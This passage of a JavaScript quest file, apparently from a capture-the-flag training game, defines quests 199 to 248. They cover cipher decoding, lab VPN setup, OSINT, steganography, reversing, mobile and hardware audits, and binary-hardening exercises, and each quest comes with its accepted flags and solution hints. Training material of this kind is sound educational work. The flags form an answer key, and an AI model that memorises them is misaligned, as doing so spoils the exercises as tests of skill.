    'Chain: jwtdec <jwt> -> vigenere-dec SHIELD <sig>', 'jwtdec',
    'Combining structured token parsing with classical cipher analysis mirrors real C2 triage.',
    { category: 'Crypto' }),

  makeQuest(199, 'elite', 'Codec & Crypto Lab', 'Repeating-Key XOR + Base64 Payload Boss',
    `[CRYPTO BOSS] Captured hex stream XORed with key "APEX" over Base64: "${xorKeyHex(b64('FS{CRYPTO_ENGINEER}'), 'APEX')}". Chain "xor APEX <hex>" -> "b64dec <out>"!`,
    ['fs{crypto_engineer}', 'crypto_engineer'],
    'Chain: xor APEX <hex> -> b64dec <output>', 'xor',
    'Deobfuscating multi-stage XOR + Base64 loaders offline protects sensitive client IOCs.',
    { category: 'Crypto' }),

  makeQuest(200, 'elite', 'Crypto Finale', 'Cipher Capstone (Base64 -> Rev -> Atbash)',
    `[CRYPTO BOSS] Unwrap the World Key Shard "${b64(rev(atbash('FS{GRANDMASTER_200_WORLD}')))}" (b64dec -> rev -> atbash) offline!`,
    ['fs{grandmaster_200_world}', 'grandmaster_200_world'],
    'Chain: b64dec <token> -> rev <out> -> atbash <out>', 'b64dec',
    'Offline cryptographic workflows ensure zero operational leakage during high-stakes investigations.',
    { category: 'Crypto' }),

  /* ==================== LAB VPN & 12-VM CYBER-RANGE LIVE OPS (201 - 210) ==================== */
  makeQuest(201, 'easy', 'VPN Setup & Lab Ops', 'Lab VPN #01 — Generate WireGuard Split-Tunnel Config',
    '[⚡ LIVE ACTION] Generate your Cyber-Range WireGuard split-tunnel profile LIVE right now by running "vpn-gen wireguard" (auto-verifies without typing "flag"!).',
    ['fs{vpn_gen_wg}'],
    'Execute live command: vpn-gen wireguard', 'vpn-gen',
    'Reviewing [Interface] Address/DNS and [Peer] AllowedIPs before bringing up a tunnel prevents routing mistakes.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^vpn-gen(\\s+wireguard)?$'], actionExample: 'vpn-gen wireguard' }),

  makeQuest(202, 'easy', 'VPN Setup & Lab Ops', 'Lab VPN #02 — Generate OpenVPN AES-256-GCM Profile',
    '[⚡ LIVE ACTION] Generate an authenticated OpenVPN (.ovpn) cyber-range profile LIVE right now by running "vpn-gen openvpn"!',
    ['fs{vpn_gen_ovpn}'],
    'Execute live command: vpn-gen openvpn', 'vpn-gen',
    'OpenVPN 2.6+ with AES-256-GCM provides confidentiality and cryptographic integrity in one pass.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^vpn-gen\\s+openvpn$'], actionExample: 'vpn-gen openvpn' }),

  makeQuest(203, 'easy', 'VPN Setup & Lab Ops', 'Lab VPN #03 — Bring Cyber-Range WireGuard Tunnel UP',
    '[⚡ LIVE ACTION] Connect your workstation to the isolated 10.10.0.0/16 Cyber-Range subnet LIVE by executing "vpn-connect wg0" (or "wg-quick up wg0")!',
    ['fs{vpn_connected_wg0}'],
    'Execute live command: vpn-connect wg0', 'vpn-connect',
    'Bringing up wg0 assigns your isolated 10.10.24.14/24 lab IP so all 12 Virtual Lab VMs become reachable.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^(vpn-connect(\\s+wg0)?|wg-quick\\s+up\\s+wg0)$'], actionExample: 'vpn-connect wg0' }),

  makeQuest(204, 'easy', 'VPN Setup & Lab Ops', 'Lab VPN #04 — Verify Active Tunnel Status',
    '[⚡ LIVE ACTION] Confirm your tunnel interface, lab IP, and zero-leak DNS resolver LIVE by running "vpn-status" after connecting!',
    ['fs{vpn_status_verified}'],
    'Ensure VPN is connected ("vpn-connect wg0"), then execute: vpn-status', 'vpn-status',
    'Always verify your active wg0/tun0 IP and DNS routing before scanning authorized lab targets.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^vpn-status$'], actionExample: 'vpn-status' }),

  makeQuest(205, 'easy', 'VPN Setup & Lab Ops', 'Lab VPN #05 — Enumerate All 12 Virtual Lab VMs',
    '[⚡ LIVE ACTION] With your Lab VPN connected, list all 12 isolated Cyber-Range machines LIVE by running "boxes"!',
    ['fs{boxes_enumerated_12}'],
    'Execute live command: boxes', 'boxes',
    'Mapping authorized target scope strictly before scanning is fundamental ethical security discipline.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^boxes$'], actionExample: 'boxes' }),

  makeQuest(206, 'normal', 'VPN Setup & Lab Ops', 'Virtual Lab #06 — Live Tunnel DNS Leak Lock',
    '[⚡ LIVE ACTION] Lock your WireGuard interface DNS strictly to private lab resolver 10.10.24.1 LIVE via "patch vpn dns=10.10.24.1"!',
    ['fs{patch_vpn_dns}'],
    'Execute live command: patch vpn dns=10.10.24.1', 'patch',
    'Binding DNS inside [Interface] prevents internal lab hostnames from leaking to ISP resolvers.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+vpn\\s+dns=10\\.10\\.24\\.1$'], actionExample: 'patch vpn dns=10.10.24.1' }),

  makeQuest(207, 'normal', 'VPN Setup & Lab Ops', 'Virtual Lab #07 — Live UFW/nftables VPN Kill-Switch',
    '[⚡ LIVE ACTION] Enforce a default-deny egress firewall kill-switch outside wg0 LIVE via "patch vpn killswitch" (or "ufw default deny outgoing")!',
    ['fs{patch_vpn_killswitch}'],
    'Execute live command: patch vpn killswitch', 'patch',
    'A strict egress kill-switch prevents clearnet IP leaks if a VPN tunnel drops unexpectedly.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^(patch\\s+vpn\\s+killswitch|ufw\\s+default\\s+deny\\s+outgoing)$'], actionExample: 'patch vpn killswitch' }),

  makeQuest(208, 'normal', 'VPN Setup & Lab Ops', 'Virtual Lab #08 — Scan VPN Bastion Gateway (lab-vpn-02)',
    '[⚡ LIVE ACTION] Connect your Lab VPN ("vpn-connect wg0") and enumerate the bastion gateway LIVE via "nmap 10.10.24.10" or "scan lab-vpn-02"!',
    ['fs{scan_lab_vpn_02}'],
    'Step 1: vpn-connect wg0  |  Step 2: scan lab-vpn-02 (or nmap 10.10.24.10)', 'scan',
    'Enumerating authorized VPN-isolated bastion gateways teaches safe network reconnaissance.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^(scan|nmap)(\\s+-[a-z0-9]+)*\\s+(lab-vpn-02(\\.fs\\.local)?|10\\.10\\.24\\.10)$'], actionExample: 'scan lab-vpn-02' }),

  makeQuest(209, 'hard', 'VPN Setup & Lab Ops', 'Virtual Lab #09 — Live SSH ProxyJump Bastion Hop',
    '[⚡ LIVE ACTION] Hop through bastion 10.10.24.10 to internal SIEM node 10.10.60.55 WITHOUT copying your private key onto the bastion! Execute LIVE: "ssh -J bastion@10.10.24.10 analyst@10.10.60.55"!',
    ['fs{ssh_proxyjump_ok}'],
    'Execute live command: ssh -J bastion@10.10.24.10 analyst@10.10.60.55', 'ssh',
    'OpenSSH -J (ProxyJump) forwards encrypted TCP streams cleanly while keeping private keys strictly on your local workstation.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^ssh\\s+-j\\s+\\S+@?(10\\.10\\.24\\.10|lab-vpn-02)\\s+\\S+@?(10\\.10\\.60\\.55|lab-soc-10)$'], actionExample: 'ssh -J bastion@10.10.24.10 analyst@10.10.60.55' }),

  makeQuest(210, 'elite', 'Cyber-Range Capstone', 'Virtual Lab #10 — Zero-Trust Defense Core Enumeration',
    '[⚡ LIVE ACTION] Connect your Lab VPN ("vpn-connect wg0") and enumerate the Zero-Trust National Defense Core VM LIVE via "scan lab-zero-12" (or "nmap 10.10.99.99")!',
    ['fs{scan_lab_zero_12}', 'zero trust', 'microsegmentation'],
    'Connect VPN ("vpn-connect wg0"), then run: scan lab-zero-12 (or nmap 10.10.99.99)', 'scan',
    'Zero Trust Microsegmentation verifies every identity, workload, and encrypted tunnel continuously.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^(scan|nmap)(\\s+-[a-z0-9]+)*\\s+(lab-zero-12(\\.fs\\.local)?|10\\.10\\.99\\.99)$'], actionExample: 'scan lab-zero-12' }),

  /* ==================== +40 BRAND-NEW 9-CATEGORY INTERACTIVE MISSIONS (211 - 250) ==================== */
  /* --- 10 NEW EASY MISSIONS (211 - 220): Beginner Path — OSINT, Stego, Forensics, Misc --- */
  makeQuest(211, 'easy', 'OSINT // Cert Transparency', 'OSINT #01: Certificate Transparency Hidden SAN Hunt',
    '[OSINT LAB] Inspect the TLS certificate for "lab-vault-01.fs.local" using built-in "tls-cert lab-vault-01.fs.local" to uncover a hidden staging subdomain in Subject Alternative Names (SANs) and capture its FS{...} flag!',
    ['fs{ct_san_9941}'],
    'Run: tls-cert lab-vault-01.fs.local', 'tls-cert',
    'Certificate Transparency logs publicly record every issued TLS certificate — revealing forgotten dev/staging subdomains.',
    { category: 'OSINT' }),

  makeQuest(212, 'easy', 'OSINT // ASN & WHOIS', 'OSINT #02: Attacker Exit Relay ASN Correlation',
    '[OSINT LAB] Correlate the brute-force IP from auth.log (185.220.101.45) using built-in "whois-lab 185.220.101.45" and submit its OSINT Correlation FS{...} flag!',
    ['fs{asn_205100_exit}'],
    'Run: whois-lab 185.220.101.45', 'whois-lab',
    'Checking ASN/WHOIS ownership immediately tells analysts whether an IP belongs to a Tor/VPN exit, cloud host, or residential ISP.',
    { category: 'OSINT' }),

  makeQuest(213, 'easy', 'OSINT // Commit Forensics', 'OSINT #03: Public Git Commit History Secret Hunt',
    '[OSINT LAB] A developer deleted a hardcoded API token in HEAD, thinking it vanished! Inspect commit history via built-in "git-log" and capture the leaked token from commit 7c88d10!',
    ['fs{git_hist_7c88}'],
    'Run: git-log and inspect commit 7c88d10.', 'git-log',
    'Deleting a secret in a newer Git commit leaves it forever in commit history — rotate leaked tokens immediately!',
    { category: 'OSINT' }),

  makeQuest(214, 'easy', 'OSINT // DNS Encoding', 'OSINT #04: Passive DNS TXT Base64 Beacon Hunt',
    '[OSINT LAB] Query "dig c2-sync.fs.local", grab the Base64 TXT payload, and decode it offline with "b64dec" to capture the flag!',
    ['fs{osint_dns_txt_b64}'],
    'Chain: dig c2-sync.fs.local -> b64dec <txt_value>', 'dig',
    'Adversaries stash stage-1 commands inside DNS TXT records; passive DNS correlation unmasks them cleanly.',
    { category: 'OSINT' }),

  makeQuest(215, 'easy', 'Stego // EXIF Metadata', 'Stego #01: Hidden JPEG EXIF User Comment',
    '[STEGO LAB] Inspect "exiftool banner_exif.jpg" — a Base64 secret hides inside the EXIF User Comment! Decode it offline via "b64dec" to capture the flag!',
    ['fs{exif_meta_b64}'],
    'Chain: exiftool banner_exif.jpg -> b64dec <User Comment>', 'exiftool',
    'Always inspect EXIF metadata in forensic images AND strip EXIF/GPS tags before publishing photos online!',
    { category: 'Stego' }),

  makeQuest(216, 'easy', 'Stego // Zero-Width Unicode', 'Stego #02: Invisible Zero-Width Unicode Extraction',
    '[STEGO LAB] Inspect "memo_zwc.txt" — it looks normal, yet hides 184 invisible U+200B/U+200C codepoints! Extract them live with built-in "stego zwc memo_zwc.txt"!',
    ['fs{zwc_invisible_text}'],
    'Run: stego zwc memo_zwc.txt', 'stego',
    'Zero-width Unicode characters can watermark confidential leaks or hide covert payloads inside plain text.',
    { category: 'Stego' }),

  makeQuest(217, 'easy', 'Stego // File Carving', 'Stego #03: Appended Archive After PNG IEND',
    '[STEGO LAB] Inspect "hud_trailer.png" using built-in "binwalk hud_trailer.png" — a hidden ZIP archive was concatenated right after the PNG IEND footer! Submit the carved FS{...} flag!',
    ['fs{png_iend_carved}'],
    'Run: binwalk hud_trailer.png', 'binwalk',
    'Image viewers stop rendering at IEND (PNG) or FFD9 (JPEG), letting hidden archives sit invisibly in trailing bytes.',
    { category: 'Stego' }),

  makeQuest(218, 'easy', 'Misc // Field Notes', 'Misc #01: Live CTF Investigation Notebook Setup',
    '[⚡ LIVE ACTION] Follow the Recommended Beginner Path: record your first live investigation note right inside TTY0 by running "notes add Checked lab-vault-01 recon" (any note text works!).',
    ['fs{notes_recorded}'],
    'Execute live command: notes add <your observation>', 'notes',
    'Professional pentesters and DFIR analysts log every command, hypothesis, and finding systematically.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^notes\\s+add\\s+.{3,}$'], actionExample: 'notes add Checked lab-vault-01 recon' }),

  makeQuest(219, 'easy', 'Misc // Beginner Path', 'Misc #02: Review Official 9-Category Beginner Roadmap',
    '[⚡ LIVE ACTION] Open TerminalDeck\'s Built-In Recommended Beginner Path & 9-Category Core Tools Field Manual LIVE by running "path" (or "learn")!',
    ['fs{beginner_path_read}'],
    'Execute live command: path', 'path',
    'Starting with Easy Web, Forensics, OSINT & Misc before tackling Reversing, Pwn & Hardware builds unstoppable momentum.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^(path|learn|roadmap)$'], actionExample: 'path' }),

  makeQuest(220, 'easy', 'OSINT // RFC Attribution', 'OSINT #05: Reverse-Shell Infrastructure WHOIS Lookup',
    '[OSINT LAB] Look up the cron reverse-shell IP (198.51.100.77) via built-in "whois-lab 198.51.100.77" and submit its FS{...} OSINT flag!',
    ['fs{whois_as64512_77}'],
    'Run: whois-lab 198.51.100.77', 'whois-lab',
    'Correlating outbound C2 IPs against WHOIS/ASN records distinguishes testnets, bulletproof hosts, and hijacked servers.',
    { category: 'OSINT' }),

  /* --- 12 NEW NORMAL/MEDIUM MISSIONS (221 - 232): Stego, Reversing, Mobile & Hardware, OSINT --- */
  makeQuest(221, 'normal', 'Stego // LSB Bit-Plane', 'Stego #04: PNG Least-Significant-Bit Recovery',
    '[STEGO LAB] Run "stego lsb signal_lsb.png" to extract hidden bits from the RGB least-significant bit planes, then decode the hex stream via "hex2txt"!',
    ['fs{lsb_bitplane_01}'],
    'Chain: stego lsb signal_lsb.png -> hex2txt <hex>', 'stego',
    'Modifying the least significant bit of pixel channels hides data invisibly to human eyes while remaining detectable via statistical steganalysis.',
    { category: 'Stego' }),

  makeQuest(222, 'normal', 'Stego // Audio Forensics', 'Stego #05: WAV 18kHz Spectrogram Morse Decode',
    '[STEGO LAB] Inspect "exiftool radar_audio.wav" to read the 18kHz spectrogram Morse tone, then decode it with "morse-dec"!',
    ['stego wave', 'stegowave'],
    'Chain: exiftool radar_audio.wav -> morse-dec <morse>', 'exiftool',
    'Ultrasonic audio spectrograms and RIFF chunks can carry hidden messages outside normal hearing range.',
    { category: 'Stego' }),

  makeQuest(223, 'normal', 'Stego // Audio Carving', 'Stego #06: WAV RIFF LIST/INFO Chunk Carving',
    '[STEGO LAB] Scan "radar_audio.wav" with built-in "binwalk radar_audio.wav" to inspect its hidden LIST/INFO metadata chunk and capture the FS{...} flag!',
    ['fs{wav_spectro_18k}'],
    'Run: binwalk radar_audio.wav', 'binwalk',
    'Binary container formats like RIFF/WAV, PNG, and PDF support arbitrary auxiliary metadata chunks.',
    { category: 'Stego' }),

  makeQuest(224, 'normal', 'Reversing // Static Math', 'Reversing #01: ELF64 License Serial Equation',
    '[REVERSING LAB] Inspect "license_check.elf" using "objdump license_check.elf" (or "decompile license_check.elf"). Solve the exact integer x where (x * 3) + 42 == 357 and submit FS{REV_MATH_<x>}!',
    ['fs{rev_math_105}', '105'],
    'Run: decompile license_check.elf -> solve (357 - 42) / 3 = 105 -> flag FS{REV_MATH_105}', 'objdump',
    'Reading basic x86-64 arithmetic (imul, add, cmp) lets reverse engineers understand validation logic without brute-forcing.',
    { category: 'Reversing' }),

  makeQuest(225, 'normal', 'Reversing // Python Bytecode', 'Reversing #02: Obfuscated Python Dropper Bytecode',
    '[REVERSING LAB] Inspect "obf_dropper.py" via "decompile obf_dropper.py" (or "objdump obf_dropper.py"), reverse the string ("[:: -1]") via "rev", then decode with "b64dec"!',
    ['fs{py_bytecode_rev}'],
    'Chain: decompile obf_dropper.py -> rev <str> -> b64dec <out>', 'decompile',
    'Decompiling Python bytecode and unwrapping string slices exposes hidden dropper payloads safely without executing them.',
    { category: 'Reversing' }),

  makeQuest(226, 'normal', 'Reversing // Static XOR', 'Reversing #03: Stripped ELF XOR Config Loop',
    '[REVERSING LAB] Inspect "xor_vault.bin" via "objdump xor_vault.bin" — find the XOR key in register BL (0x4D) and decrypt .rodata enc_bytes using "xor 0x4D <hex>"!',
    ['fs{rev_xor_4d}'],
    'Chain: objdump xor_vault.bin -> xor 0x4d <enc_bytes>', 'objdump',
    'Spotting single-byte XOR decryption loops in disassembly lets analysts extract embedded C2 configs statically.',
    { category: 'Reversing' }),

  makeQuest(227, 'normal', 'Mobile & Hardware // Android', 'Mobile #01: Android APK Manifest & Strings Audit',
    '[MOBILE LAB] Audit "fintech_lab.apk" using "apk-inspect fintech_lab.apk" — spot android:debuggable="true", exported WebView, and decode api_pin_hash_b64 via "b64dec"!',
    ['fs{apk_exported_false}'],
    'Chain: apk-inspect fintech_lab.apk -> b64dec <api_pin_hash_b64>', 'apk-inspect',
    'Static APK analysis (AndroidManifest.xml + resources) catches exported components, debuggable flags, and embedded secrets immediately.',
    { category: 'Mobile & Hardware' }),

  makeQuest(228, 'normal', 'Mobile & Hardware // iOS', 'Mobile #02: iOS Info.plist ATS & Keychain Audit',
    '[MOBILE LAB] Audit "ios_wallet.plist" via "plist-inspect ios_wallet.plist" — spot NSAllowsArbitraryLoads=true, weak Keychain accessibility, and decode LabAuditToken via "rot13"!',
    ['fs{ios_ats_strict}'],
    'Chain: plist-inspect ios_wallet.plist -> rot13 <LabAuditToken>', 'plist-inspect',
    'Keep App Transport Security (ATS) strictly enabled and store secrets with kSecAttrAccessibleWhenUnlockedThisDeviceOnly.',
    { category: 'Mobile & Hardware' }),

  makeQuest(229, 'normal', 'Mobile & Hardware // IoT BLE', 'Hardware #01: Smart-Lock BLE GATT Unauthenticated Audit',
    '[HARDWARE LAB] Inspect "smartlock_ble.gatt" via "firmware-inspect smartlock_ble.gatt" — spot the unauthenticated WRITE_WITHOUT_RESPONSE characteristic and decode Char 0xFF12 via "b32dec"!',
    ['fs{ble_gatt_auth}'],
    'Chain: firmware-inspect smartlock_ble.gatt -> b32dec <Char 0xFF12 value>', 'firmware-inspect',
    'BLE IoT devices must require LE Secure Connections bonding + cryptographic challenge-response nonces on write characteristics.',
    { category: 'Mobile & Hardware' }),

  makeQuest(230, 'normal', 'Mobile & Hardware // Router FW', 'Hardware #02: Router Firmware UART & NV_RAM Extraction',
    '[HARDWARE LAB] Inspect "router_fw_v2.bin" via "firmware-inspect router_fw_v2.bin" — spot the unauthenticated 115200-baud UART root shell and decode NV_RAM_KEY via "hex2txt"!',
    ['fs{uart_115200_lock}'],
    'Chain: firmware-inspect router_fw_v2.bin -> hex2txt <NV_RAM_KEY>', 'firmware-inspect',
    'Hardening embedded hardware requires disabling production UART shells, blowing JTAG/SWD debug fuses, and signing firmware images.',
    { category: 'Mobile & Hardware' }),

  makeQuest(231, 'normal', 'Pwn // Binary Defense', 'Pwn Defense #01: ELF Mitigation Checksec Audit',
    '[BINARY DEFENSE] Run built-in "checksec legacy_auth.elf" to inspect its compiler protections (RELRO, Stack Canary, NX, PIE) and submit its AUDIT_FLAG!',
    ['fs{checksec_no_canary_nx}'],
    'Run: checksec legacy_auth.elf', 'checksec',
    'Always inspect binaries with checksec — missing NX, Stack Canary, PIE, and Full RELRO turn memory bugs into critical compromises.',
    { category: 'Pwn' }),

  makeQuest(232, 'normal', 'Pwn // Binary Defense', 'Pwn Defense #02: Live Compiler Hardening Flag Patch',
    '[⚡ LIVE ACTION] Harden "legacy_auth.elf" with Stack Canary, NX, PIE, and Full RELRO (-fstack-protector-strong -Wl,-z,relro,-z,now -fPIE -pie) LIVE via "patch compiler hardened-elf"!',
    ['fs{patch_compiler_hardened}'],
    'Execute live command: patch compiler hardened-elf', 'patch',
    'Modern compiler hardening flags provide powerful defense-in-depth against memory corruption bugs.',
    { category: 'Pwn', missionType: 'live-action', actionPatterns: ['^patch\\s+compiler\\s+hardened-elf$'], actionExample: 'patch compiler hardened-elf' }),

  /* --- 9 NEW HARD MISSIONS (233 - 241): Pwn Defense, Reversing, Stego, Mobile/HW --- */
  makeQuest(233, 'hard', 'Pwn // Binary Defense', 'Pwn Defense #03: Stack Frame Offset Math (gdb-lab)',
    '[BINARY DEFENSE] Inspect "gdb-lab legacy_auth.elf" — examine the stack frame distance from username[48] (rbp-0x40) to is_admin (rbp-0x10) to understand why unbounded gets() corrupts adjacent variables, then submit the AUDIT_FLAG!',
    ['fs{stack_offset_48}'],
    'Run: gdb-lab legacy_auth.elf', 'gdb-lab',
    'Understanding stack layout proves why replacing unbounded gets()/strcpy() with bounded fgets()/strlcpy() or Rust is essential.',
    { category: 'Pwn' }),

  makeQuest(234, 'hard', 'Pwn // Binary Defense', 'Pwn Defense #04: Format-String Vulnerability Audit',
    '[BINARY DEFENSE] Inspect "checksec fmt_logger.elf" AND "gdb-lab fmt_logger.elf" — spot why passing user_input directly to printf(user_input) leaks stack pointers, and submit the safe-fix AUDIT_FLAG!',
    ['fs{fmt_str_safe_s}', 'fs{gdb_fmt_literal}'],
    'Run: checksec fmt_logger.elf  OR  gdb-lab fmt_logger.elf', 'checksec',
    'Always supply a compile-time literal format specifier printf("%s", buf) and compile with -Wformat-security.',
    { category: 'Pwn' }),

  makeQuest(235, 'hard', 'Pwn // Binary Defense', 'Pwn Defense #05: 16-Bit Integer Overflow Wrap Audit',
    '[BINARY DEFENSE] Inspect "checksec alloc_calc.elf" AND "gdb-lab alloc_calc.elf" — trace how uint16_t (16385 * 4) wraps modulo 65536 down to 4 bytes, and submit the AUDIT_FLAG!',
    ['fs{int16_wrap_4bytes}', 'fs{checked_mul_safe}'],
    'Run: checksec alloc_calc.elf  OR  gdb-lab alloc_calc.elf', 'gdb-lab',
    'Use checked integer arithmetic (__builtin_mul_overflow / Rust checked_mul) before every heap allocation calculation.',
    { category: 'Pwn' }),

  makeQuest(236, 'hard', 'Reversing // WebAssembly', 'Reversing #04: WASM Gate Dual-Cipher Reverse',
    '[REVERSING LAB] Inspect "wasm_gate.wasm" via "decompile wasm_gate.wasm" — invert the validation pipeline (Atbash -> Caesar -9) offline and wrap the recovered word in FS{...}!',
    ['fs{wasm_lock}', 'wasm_lock'],
    'Chain: decompile wasm_gate.wasm -> atbash <target> -> caesar -9 <out> -> flag FS{WASM_LOCK}', 'decompile',
    'Client-side WebAssembly logic is fully inspectable by analysts — never trust client-only gate checks for server secrets.',
    { category: 'Reversing' }),

  makeQuest(237, 'hard', 'Reversing // Live Memory Safety', 'Reversing #05: Live Memory-Safe Language Migration Policy',
    '[⚡ LIVE ACTION] Adopt CISA/NSA memory-safety guidance by migrating the unsafe C parser service to Rust/WebAssembly sandboxing LIVE via "patch parser rust-safe"!',
    ['fs{patch_parser_rust}'],
    'Execute live command: patch parser rust-safe', 'patch',
    'Memory-safety bugs drive ~70% of critical CVEs — adopting Rust or bounds-checked runtimes kills entire vulnerability classes.',
    { category: 'Pwn', missionType: 'live-action', actionPatterns: ['^patch\\s+parser\\s+rust-safe$'], actionExample: 'patch parser rust-safe' }),

  makeQuest(238, 'hard', 'Mobile & Hardware // Hardware Lock', 'Hardware #03: Live Production UART & JTAG Fuse Lock',
    '[⚡ LIVE ACTION] Earlier "firmware-inspect router_fw_v2.bin" revealed an unauthenticated UART root shell! Blow debug fuses & disable UART root shell LIVE via "patch hardware lock-uart-jtag"!',
    ['fs{patch_hw_uart}'],
    'Execute live command: patch hardware lock-uart-jtag', 'patch',
    'Locking JTAG/SWD debug interfaces and disabling UART shells prevents trivial physical firmware extraction.',
    { category: 'Mobile & Hardware', missionType: 'live-action', actionPatterns: ['^patch\\s+hardware\\s+lock-uart-jtag$'], actionExample: 'patch hardware lock-uart-jtag' }),

  makeQuest(239, 'hard', 'Mobile & Hardware // BLE Hardening', 'Hardware #04: Live BLE LE Secure Connections Bonding',
    '[⚡ LIVE ACTION] Require cryptographic pairing + replay-resistant nonces on BLE characteristic 0xFF11 LIVE via "patch ble require-bonding"!',
    ['fs{patch_ble_bond}'],
    'Execute live command: patch ble require-bonding', 'patch',
    'Enforcing BLE LE Secure Connections bonding with nonces blocks unauthorized wireless replay commands.',
    { category: 'Mobile & Hardware', missionType: 'live-action', actionPatterns: ['^patch\\s+ble\\s+require-bonding$'], actionExample: 'patch ble require-bonding' }),

  makeQuest(240, 'hard', 'Mobile & Hardware // iOS Hardening', 'Mobile #03: Live iOS ATS Strict HTTPS Enforcement',
    '[⚡ LIVE ACTION] Earlier "plist-inspect ios_wallet.plist" found NSAllowsArbitraryLoads=true! Enforce strict App Transport Security HTTPS LIVE via "patch ios ats-strict"!',
    ['fs{patch_ios_ats}'],
    'Execute live command: patch ios ats-strict', 'patch',
    'Keeping iOS ATS enabled prevents cleartext HTTP leaks and enforces TLS 1.2+/1.3 certificate validation.',
    { category: 'Mobile & Hardware', missionType: 'live-action', actionPatterns: ['^patch\\s+ios\\s+ats-strict$'], actionExample: 'patch ios ats-strict' }),

  makeQuest(241, 'hard', 'Stego // Metadata OPSEC', 'Stego #07: Live Image Upload EXIF Strip Pipeline',
    '[⚡ LIVE ACTION] Earlier "exiftool banner_exif.jpg" showed hidden EXIF comments! Enable automatic server-side EXIF/GPS stripping on all uploaded images LIVE via "patch media strip-exif"!',
    ['fs{patch_media_exif}'],
    'Execute live command: patch media strip-exif', 'patch',
    'Re-encoding uploads and stripping EXIF metadata protects user privacy (GPS coordinates) and removes embedded stego/polyglot blobs.',
    { category: 'Stego', missionType: 'live-action', actionPatterns: ['^patch\\s+media\\s+strip-exif$'], actionExample: 'patch media strip-exif' }),

  /* --- 9 NEW ELITE APEX BOSS MISSIONS (242 - 250): Multi-Domain Boss Chains --- */
  makeQuest(242, 'elite', 'OSINT // Full Chain Boss', 'ELITE OSINT Boss: Multi-Source Infrastructure Correlation',
    '[ELITE OSINT] Correlate 3 passive lab artifacts: "tls-cert lab-vault-01.fs.local", "whois-lab 185.220.101.45", and "git-log" — compute the SHA-256 of "9941:AS205100:7c88d10" using "hash 9941:AS205100:7c88d10" and submit the first 10 hex chars!',
    ['__HASH_Q242__'],
    'Verify CT SAN (9941), ASN (AS205100), commit (7c88d10), then run: hash 9941:AS205100:7c88d10 -> first 10 hex chars!', 'hash',
    'Synthesizing CT logs, ASN/WHOIS, and Git history creates verifiable passive threat-intelligence dossiers.',
    { category: 'OSINT', difficultyFeel: 'Apex Boss' }),

  makeQuest(243, 'elite', 'Reversing // Multi-Stage Boss', 'ELITE Reversing Boss: Dual-Artifact Key Synthesis',
    '[ELITE REVERSING] Combine the serial integer from "decompile license_check.elf" (105) with the XOR key byte from "objdump xor_vault.bin" (4D): run "hmac 105-4D rev-master" and submit the first 10 hex chars!',
    ['__HMAC_Q243__'],
    'Solve license_check.elf (105) & xor_vault.bin (4D), then run: hmac 105-4D rev-master -> first 10 hex chars!', 'hmac',
    'Linking constants extracted across multiple binaries mirrors real multi-module malware family reverse engineering.',
    { category: 'Reversing', difficultyFeel: 'Apex Boss' }),

  makeQuest(244, 'elite', 'Pwn // Binary Defense Boss', 'ELITE Pwn Defense Boss: Full Stack + Heap Safety Verification',
    '[ELITE BINARY DEFENSE] Combine the exact stack offset from "gdb-lab legacy_auth.elf" (48) and the wrapped allocation bytes from "gdb-lab alloc_calc.elf" (4): run "hash offset48-wrap4" and submit the first 10 hex chars!',
    ['__HASH_Q244__'],
    'Inspect gdb-lab legacy_auth.elf (48) & gdb-lab alloc_calc.elf (4), then run: hash offset48-wrap4 -> first 10 hex chars!', 'gdb-lab',
    'Mastering both stack layout bounds and integer wrap-around arithmetic equips engineers to audit C/C++ code safely.',
    { category: 'Pwn', difficultyFeel: 'Apex Boss' }),

  makeQuest(245, 'elite', 'Stego // Multi-Media Boss', 'ELITE Stego Boss: 3-Medium Forensic Synthesis',
    `[ELITE STEGO] Unwrap this combined 3-layer stego evidence blob (Base32 -> Base64 -> ROT13): "${b32(b64(caesar('FS{STEGO_TRI_MASTER}', 13)))}" offline in TerminalDeck!`,
    ['fs{stego_tri_master}'],
    'Chain: b32dec <blob> -> b64dec <out> -> rot13 <out>  (or open "codec" + AUTO-DECODE!)', 'autodecode',
    'Chaining decoders offline cleanly uncovers nested payloads carved from EXIF, PNG trailers, and audio streams.',
    { category: 'Stego', difficultyFeel: 'Apex Boss' }),

  makeQuest(246, 'elite', 'Mobile & Hardware // Boss', 'ELITE Mobile & Hardware Boss: Full IoT/Mobile Audit Synthesis',
    '[ELITE MOBILE/HW] Combine the router UART baud rate from "firmware-inspect router_fw_v2.bin" (115200) and the BLE GATT door service UUID from "firmware-inspect smartlock_ble.gatt" (0xFF10): run "hmac 115200 0xFF10" and submit the first 10 hex chars!',
    ['__HMAC_Q246__'],
    'Check firmware-inspect router_fw_v2.bin (115200) & smartlock_ble.gatt (0xFF10), then run: hmac 115200 0xFF10 -> first 10 hex chars!', 'firmware-inspect',
    'Full-stack IoT audits inspect mobile apps, wireless BLE/Wi-Fi protocols, AND underlying embedded firmware together.',
    { category: 'Mobile & Hardware', difficultyFeel: 'Apex Boss' }),

  makeQuest(247, 'elite', 'Web // Full-Chain Recon Boss', 'ELITE Web Boss: Cross-VM Multi-Endpoint Correlation',
    '[ELITE WEB] Correlate 3 live sandbox targets: "curl http://10.10.20.22/swagger.json" (2022), "curl http://10.10.35.60/account/settings/avatar.css" (3560), and "curl http://10.10.50.90/static/app.bundle.js" (9042). Run "hash 2022-3560-9042" and submit the first 10 hex chars!',
    ['__HASH_Q247__'],
    'Probe all 3 targets via curl, then run: hash 2022-3560-9042 -> first 10 hex chars!', 'curl',
    'Real enterprise web assessments correlate exposed specs, CDN caching flaws, and frontend secret leaks across microservices.',
    { category: 'Web', difficultyFeel: 'Apex Boss' }),

  makeQuest(248, 'elite', 'Forensics // Full IR Boss', 'ELITE DFIR Boss: Multi-Log Timeline Reconstruction',
